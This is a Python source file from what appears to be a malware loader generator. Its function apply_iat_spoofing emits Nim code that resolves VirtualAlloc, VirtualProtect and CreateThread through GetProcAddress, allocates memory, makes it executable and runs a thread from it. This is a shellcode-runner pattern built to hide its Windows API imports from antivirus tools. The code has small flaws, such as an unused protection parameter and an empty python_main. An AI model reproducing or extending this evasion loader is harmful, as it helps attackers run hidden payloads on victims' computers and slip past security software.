

def apply_iat_spoofing():
    return """

proc iat_VirtualAlloc(kernel32:HMODULE,len:SIZE_T): LPVOID=
  let address_VirtualAlloc = GetProcAddress(kernel32,"VirtualAlloc")
  # pointeur de fonction
  type VirtualAllocFunc = proc(
    address: LPVOID,
    size: SIZE_T,
    allocType:DWORD,
    protect: DWORD
    ): LPVOID {.stdcall.}

  let pointer_VirtualAlloc = cast[VirtualAllocFunc](address_VirtualAlloc)

  let buffer = pointer_VirtualAlloc(nil,len, MEM_COMMIT,PAGE_READ_WRITE)

  return buffer


proc iat_VirtualProtect(kernel32: HMODULE,mem_allocated: LPVOID,size:SIZE_T,new_protect: DWORD,old_protect: PDWORD ):bool=
  
  let address_virtualProtect = GetProcAddress(kernel32,"VirtualProtect")

  type VirtualProtectFunc = proc(
    address:LPVOID,
    size : SIZE_T,
    allocType:DWORD,
    old_protect:PDWORD): WINBOOL {.stdcall.}

  let pointer_VirtualProtect = cast[VirtualProtectFunc](address_virtualProtect)

  let ret_val= pointer_VirtualProtect(mem_allocated,size,PAGE_EXECUTE_READ, old_protect)
  return ret_val

proc iat_CreateThread(kernel32:HMODULE,threadId:LPDWORD,mem_allocated:LPTHREAD_START_ROUTINE) : HANDLE = 
  let address_CreateThread = GetProcAddress(kernel32,"CreateThread")

  type CreateThreadFunc = proc(
    security_attribute: LPSECURITY_ATTRIBUTES,
    size: SIZE_T,
    start_address: LPTHREAD_START_ROUTINE,
    parameter: LPVOID,
    flags: DWORD,
    lpThreadId: LPDWORD
  ): HANDLE {.stdcall.}
  let pointer_createThread = cast[CreateThreadFunc](address_CreateThread)

  let handle = pointer_createThread(
  nil,
  0,
  mem_allocated,
  nil,
  0,
  threadId
  )

  return handle

"""



def python_main():
    return 